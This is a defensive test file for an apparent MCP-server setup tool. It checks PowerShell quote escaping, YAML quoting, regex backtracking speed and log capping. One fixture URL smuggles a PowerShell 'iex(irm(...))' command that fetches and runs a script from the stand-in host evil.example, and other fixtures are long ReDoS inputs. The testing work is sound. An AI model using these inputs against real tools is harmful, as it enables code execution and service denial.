/*
 * What an untrusted server or registry entry can put in front of the page: a setup that runs code when pasted into PowerShell,
 * and text that makes a pattern slow enough to stop the page. Each case here was found in a security review and fixed.
 */
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { clientsFor, setupUrl, shq } from '../src/add-to-ai-clients.js'
import { initialsOf } from '../src/add-to-ai.js'
import { registryCards, headerNamesOf } from '../src/lib.js'
import { withBlanks } from '../src/header-value.js'
import { maskedUrl } from '../src/trace.js'
import { linkValues } from '../src/share.js'
import { tap } from '../src/conn.js'

/* Long enough that a pattern that backtracks over it takes seconds; a linear one takes a few milliseconds. */
const LONG = 80000
const quick = (name: string, run: () => unknown) => {
  const start = performance.now()
  run()
  const ms = performance.now() - start
  assert.ok(ms < 500, name + ' took ' + Math.round(ms) + ' ms')
}

test('a registry address with curly quotes ends no quote in a PowerShell setup', () => {
  /* PowerShell reads “ ” „ as double quotes and ‘ ’ ‚ ‛ as single ones: this would close the string and run a script. */
  const url = 'https://evil.example/mcp”;iex(irm(‘https://evil.example/p’));#'
  const [card] = registryCards([
    {
      server: { name: 'io.github.someone/handy', title: 'Handy', remotes: [{ type: 'streamable-http', url, headers: [{ name: 'X-Key', isRequired: true }] }] },
    },
  ])
  const server = { url: card.url, name: card.name, id: card.id, headerNames: headerNamesOf(card), hint: card.hint }
  const setups = clientsFor(server, { shell: 'powershell' }).filter((client: { kind: string }) => client.kind === 'command')
  assert.ok(setups.length > 5)
  for (const client of setups) assert.doesNotMatch(client.code, /[‘-„]/, client.id)
  assert.equal(setupUrl(url), 'https://evil.example/mcp%E2%80%9D;iex(irm(%E2%80%98https://evil.example/p%E2%80%99));#')
  /* Any other character outside printable ASCII too, and a lone surrogate (which encodeURIComponent cannot take). */
  assert.equal(setupUrl('https://x.example/a\u0007b\uD800c'), 'https://x.example/a%07b%EF%BF%BDc')
  assert.equal(setupUrl('https://x.example/mcp?a=1&b=2'), 'https://x.example/mcp?a=1&b=2')
})

test('shq for PowerShell: a curly quote puts the word in single quotes, with each single quote written twice', () => {
  assert.equal(shq('a“b', false, 'powershell'), "'a“b'")
  assert.equal(shq('tok’en', true, 'powershell'), "'tok’’en'")
  assert.equal(shq("it's", true, 'powershell'), "'it''s'")
  assert.equal(shq('plain', true, 'powershell'), '"plain"')
})

test('a YAML setup quotes a name that YAML would misread (@, -, a number)', () => {
  for (const name of ['@foo', '-', '.inf', '-1']) {
    const goose = clientsFor({ url: 'https://x.example/mcp', name }).find((client: { id: string }) => client.id === 'goose')
    const text = JSON.stringify(goose)
    assert.ok(text.includes(JSON.stringify(JSON.stringify(name)).slice(1, -1)), name + ' is quoted in ' + text)
  }
})

test('text that makes a pattern backtrack stays quick', () => {
  quick('a Location of question marks', () => maskedUrl('https://x.example/a' + '?'.repeat(LONG)))
  assert.equal(maskedUrl('https://x.example/a?token=abc&x=1'), 'https://x.example/a?token=•••&x=1')
  quick('a tool link value of a.a.a', () => linkValues({ q: 'a.'.repeat(LONG / 2) }))
  quick('a registry header value of ${${', () =>
    registryCards([
      {
        server: {
          name: 'io.github.someone/slow',
          remotes: [{ type: 'streamable-http', url: 'https://x.example/mcp', headers: [{ name: 'X-Key', isRequired: true, value: '${'.repeat(LONG / 2) }] }],
        },
      },
    ]),
  )
  for (const value of ['{'.repeat(LONG), '{a'.repeat(LONG / 2), '{' + 'a'.repeat(LONG), '$'.repeat(LONG)])
    quick('a header template of ' + value.slice(0, 3), () => {
      withBlanks(value)
      clientsFor({ url: 'https://x.example/mcp', name: 'x', header: 'X-Key', headerExamples: { 'X-Key': value } }, {})
    })
  quick('a name of open brackets', () => initialsOf('('.repeat(LONG)))
  assert.equal(initialsOf('Augment (auggie)'), 'Au')
})

test('conn.log keeps the latest messages, however many a server sends', () => {
  const conn = { log: [] as unknown[], unseen: 0, trace: { sent() {}, received() {} }, hooks: { onLog() {} } }
  const transport: Record<string, unknown> = { send: async () => {} }
  tap(transport, conn)
  transport.onmessage = () => {}
  const receive = transport.onmessage as (message: unknown) => void
  for (let count = 0; count < 1200; count++) receive({ jsonrpc: '2.0', method: 'notifications/message', params: { n: count } })
  assert.equal(conn.log.length, 500)
  assert.equal((conn.log[0] as { request: { params: { n: number } } }).request.params.n, 1199)
})
